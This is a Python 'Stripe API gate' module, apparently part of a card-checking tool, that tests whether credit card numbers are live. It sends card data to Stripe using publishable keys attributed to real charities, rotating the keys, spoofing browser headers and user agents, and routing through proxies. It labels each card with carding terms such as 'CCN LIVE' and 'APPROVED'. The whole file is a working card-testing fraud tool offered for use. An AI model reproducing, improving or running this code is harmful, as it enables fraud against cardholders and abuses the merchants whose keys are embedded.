"""
Stripe API Gate - Direct Stripe Tokens API with proper error handling
Makes REAL API calls to Stripe with proper validation
"""

import requests
import time
import random
from typing import Tuple, Optional, Dict
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# Stripe API endpoints
STRIPE_TOKENS_URL = "https://api.stripe.com/v1/tokens"
STRIPE_SOURCES_URL = "https://api.stripe.com/v1/sources"
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"

# Live Stripe publishable keys from real merchants
STRIPE_KEYS = [
    {
        "merchant": "directrelief.org",
        "pk": "pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz",
    },
    {
        "merchant": "alleycat.org", 
        "pk": "pk_live_51H3L9vEh71zMukUlZ51TUkmQd8PNvOO70RjDaSQMwOlliAZ5S5YtRgtuzSmKIvxRj0LcDai2JbugPEC8y5ypgADa00H85wPNhq",
    },
    {
        "merchant": "donorschoose.org",
        "pk": "pk_live_51H2kayClFZfiknz0ZOHZW5F4awL951srQfyibbHj6AhPsJJMeW8DvslUQ1BlvylhWPJ1R1YNMYHdpL3PyG6ymKEu00dNyHWgR7",
    },
    {
        "merchant": "feedingamerica.org",
        "pk": "pk_live_PIgfgtbeSSGEw3k9419FHnJE",
    },
    {
        "merchant": "foodbank.org",
        "pk": "pk_live_HkY6R5QMJyAK3pkyih4EShmZ",
    },
]

_key_index = 0


def _get_rotated_key() -> Dict:
    """Get next key in rotation"""
    global _key_index
    key = STRIPE_KEYS[_key_index % len(STRIPE_KEYS)]
    _key_index += 1
    return key


def _create_payment_method(session: requests.Session, pk: str, 
                           cc: str, mm: str, yy: str, cvv: str) -> Dict:
    """
    Create PaymentMethod via Stripe API - this is the modern approach
    that actually validates the card with the bank.
    """
    year = yy if len(yy) == 4 else f'20{yy}'
    
    headers = {
        'Authorization': f'Bearer {pk}',
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': generate_user_agent(),
        'Accept': 'application/json',
        'Origin': 'https://js.stripe.com',
        'Referer': 'https://js.stripe.com/',
    }
    
    # PaymentMethod API - creates a reusable payment method
    data = {
        'type': 'card',
        'card[number]': cc,
        'card[exp_month]': mm,
        'card[exp_year]': year,
        'card[cvc]': cvv,
        'billing_details[address][country]': 'US',
    }
    
    start = time.time()
    
    try:
        r = session.post(STRIPE_PM_URL, headers=headers, data=data, timeout=30)
        elapsed = time.time() - start
        
        result = {
            'status_code': r.status_code,
            'elapsed': elapsed,
            'response': None,
            'error': None,
        }
        
        try:
            result['response'] = r.json()
        except:
            result['error'] = f'Invalid JSON: {r.text[:100]}'
        
        return result
        
    except requests.exceptions.Timeout:
        return {'error': 'Request timeout', 'elapsed': time.time() - start}
    except requests.exceptions.ConnectionError as e:
        return {'error': f'Connection error: {str(e)[:50]}', 'elapsed': time.time() - start}
    except Exception as e:
        return {'error': str(e)[:50], 'elapsed': time.time() - start}


def _create_token(session: requests.Session, pk: str,
                  cc: str, mm: str, yy: str, cvv: str) -> Dict:
    """
    Create card token via Stripe Tokens API
    This is the classic approach.
    """
    year = yy if len(yy) == 4 else f'20{yy}'
    
    headers = {
        'Authorization': f'Bearer {pk}',
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': generate_user_agent(),
        'Accept': 'application/json',
    }
    
    data = {
        'card[number]': cc,
        'card[exp_month]': mm,
        'card[exp_year]': year,
        'card[cvc]': cvv,
    }
    
    start = time.time()
    
    try:
        r = session.post(STRIPE_TOKENS_URL, headers=headers, data=data, timeout=30)
        elapsed = time.time() - start
        
        result = {
            'status_code': r.status_code,
            'elapsed': elapsed,
            'response': None,
            'error': None,
        }
        
        try:
            result['response'] = r.json()
        except:
            result['error'] = f'Invalid JSON: {r.text[:100]}'
        
        return result
        
    except requests.exceptions.Timeout:
        return {'error': 'Request timeout', 'elapsed': time.time() - start}
    except requests.exceptions.ConnectionError as e:
        return {'error': f'Connection error: {str(e)[:50]}', 'elapsed': time.time() - start}
    except Exception as e:
        return {'error': str(e)[:50], 'elapsed': time.time() - start}


def _interpret_response(result: Dict, merchant: str) -> Tuple[str, bool]:
    """
    Interpret Stripe API response into status message
    Returns (message, is_live_card)
    """
    elapsed = result.get('elapsed', 0)
    elapsed_str = f"[{elapsed:.2f}s]"
    
    if result.get('error'):
        return (f"ERROR ⚠️ {result['error']} {elapsed_str}", False)
    
    resp = result.get('response', {})
    status = result.get('status_code', 0)
    
    # Success - token/payment method created
    if status == 200:
        if 'id' in resp:
            pm_id = resp['id']
            card_info = resp.get('card', {})
            brand = card_info.get('brand', 'Unknown')
            last4 = card_info.get('last4', '****')
            funding = card_info.get('funding', 'unknown')
            country = card_info.get('country', 'XX')
            
            # Check for CVC/AVS checks
            cvc_check = card_info.get('cvc_check')
            
            if cvc_check == 'pass':
                return (f"APPROVED ✅ {brand} ****{last4} | {funding.upper()} | {country} | CVV✓ {elapsed_str}", True)
            elif cvc_check == 'fail':
                return (f"CCN LIVE ✅ {brand} ****{last4} | CVV MISMATCH | {merchant} {elapsed_str}", True)
            elif cvc_check == 'unavailable':
                return (f"APPROVED ✅ {brand} ****{last4} | {funding.upper()} | {country} {elapsed_str}", True)
            else:
                return (f"APPROVED ✅ {brand} ****{last4} | {funding.upper()} | {country} {elapsed_str}", True)
    
    # Error responses
    if 'error' in resp:
        error = resp['error']
        error_type = error.get('type', '')
        error_code = error.get('code', '')
        message = error.get('message', 'Unknown')
        decline_code = error.get('decline_code', '')
        
        # Card validation errors (not live)
        if error_code == 'invalid_number' or 'invalid' in message.lower() and 'number' in message.lower():
            return (f"DEAD ❌ Invalid Card Number {elapsed_str}", False)
        
        if error_code == 'incorrect_number':
            return (f"DEAD ❌ Incorrect Card Number {elapsed_str}", False)
        
        if 'luhn' in message.lower():
            return (f"DEAD ❌ Failed Luhn Check {elapsed_str}", False)
        
        # Live card indicators
        if error_code == 'incorrect_cvc' or 'cvc' in error_code:
            return (f"CCN LIVE ✅ CVV Mismatch | {merchant} {elapsed_str}", True)
        
        if decline_code == 'insufficient_funds':
            return (f"CCN LIVE ✅ Insufficient Funds | {merchant} {elapsed_str}", True)
        
        if decline_code == 'do_not_honor':
            return (f"CCN LIVE ✅ Do Not Honor | Bank Decline {elapsed_str}", True)
        
        if decline_code == 'generic_decline':
            return (f"DECLINED ❌ Generic Decline | {merchant} {elapsed_str}", True)
        
        if decline_code == 'lost_card':
            return (f"DECLINED ❌ Lost Card (Flagged) {elapsed_str}", True)
        
        if decline_code == 'stolen_card':
            return (f"DECLINED ❌ Stolen Card (Flagged) {elapsed_str}", True)
        
        if decline_code == 'expired_card' or error_code == 'expired_card':
            return (f"DECLINED ❌ Expired Card {elapsed_str}", True)
        
        if decline_code == 'pickup_card':
            return (f"DECLINED ❌ Pickup Card (Fraud Alert) {elapsed_str}", True)
        
        if error_code == 'card_declined':
            return (f"DECLINED ❌ Card Declined | {decline_code or message[:30]} {elapsed_str}", True)
        
        if error_code == 'processing_error':
            return (f"ERROR ⚠️ Processing Error {elapsed_str}", False)
        
        if 'rate_limit' in error_type.lower():
            return (f"ERROR ⚠️ Rate Limited - Try Again {elapsed_str}", False)
        
        if 'test' in message.lower():
            return (f"DEAD ❌ Test Card Rejected {elapsed_str}", False)
        
        # Default error
        return (f"DECLINED ❌ {error_code}: {message[:40]} {elapsed_str}", True)
    
    # Unknown response
    return (f"ERROR ⚠️ Unknown response: HTTP {status} {elapsed_str}", False)


def stripe_direct_check(cc: str, mm: str, yy: str, cvv: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via Stripe Tokens API
    Makes REAL API call to Stripe
    
    Returns: (status_message, success)
    """
    session = requests.Session()
    
    if proxy:
        try:
            from gates.utilities import parse_proxy
            proxies = parse_proxy(proxy)
            if proxies:
                session.proxies = proxies
        except:
            pass
    
    # Get a key
    key_info = _get_rotated_key()
    pk = key_info['pk']
    merchant = key_info['merchant']
    
    # Try PaymentMethod API first (more modern)
    result = _create_payment_method(session, pk, cc, mm, yy, cvv)
    
    # If that fails with certain errors, try Token API
    if result.get('error') and 'endpoint' in str(result.get('error', '')).lower():
        result = _create_token(session, pk, cc, mm, yy, cvv)
    
    # If both fail, try next key
    if result.get('error') and 'rate' not in str(result.get('error', '')).lower():
        for _ in range(2):  # Try 2 more keys
            key_info = _get_rotated_key()
            pk = key_info['pk']
            merchant = key_info['merchant']
            result = _create_token(session, pk, cc, mm, yy, cvv)
            if not result.get('error'):
                break
    
    message, is_live = _interpret_response(result, merchant)
    
    session.close()
    
    return (message, is_live)


def health_check() -> bool:
    """Verify Stripe API is reachable"""
    try:
        r = requests.get("https://api.stripe.com/", timeout=10)
        return r.status_code == 200
    except:
        return False


if __name__ == "__main__":
    # Test
    import sys
    if len(sys.argv) >= 5:
        cc, mm, yy, cvv = sys.argv[1:5]
    else:
        cc = "4242424242424242"
        mm = "12"
        yy = "28"
        cvv = "123"
    
    print(f"Testing: {cc[:6]}...{cc[-4:]}")
    result, success = stripe_direct_check(cc, mm, yy, cvv)
    print(f"Result: {result}")
    print(f"Success: {success}")
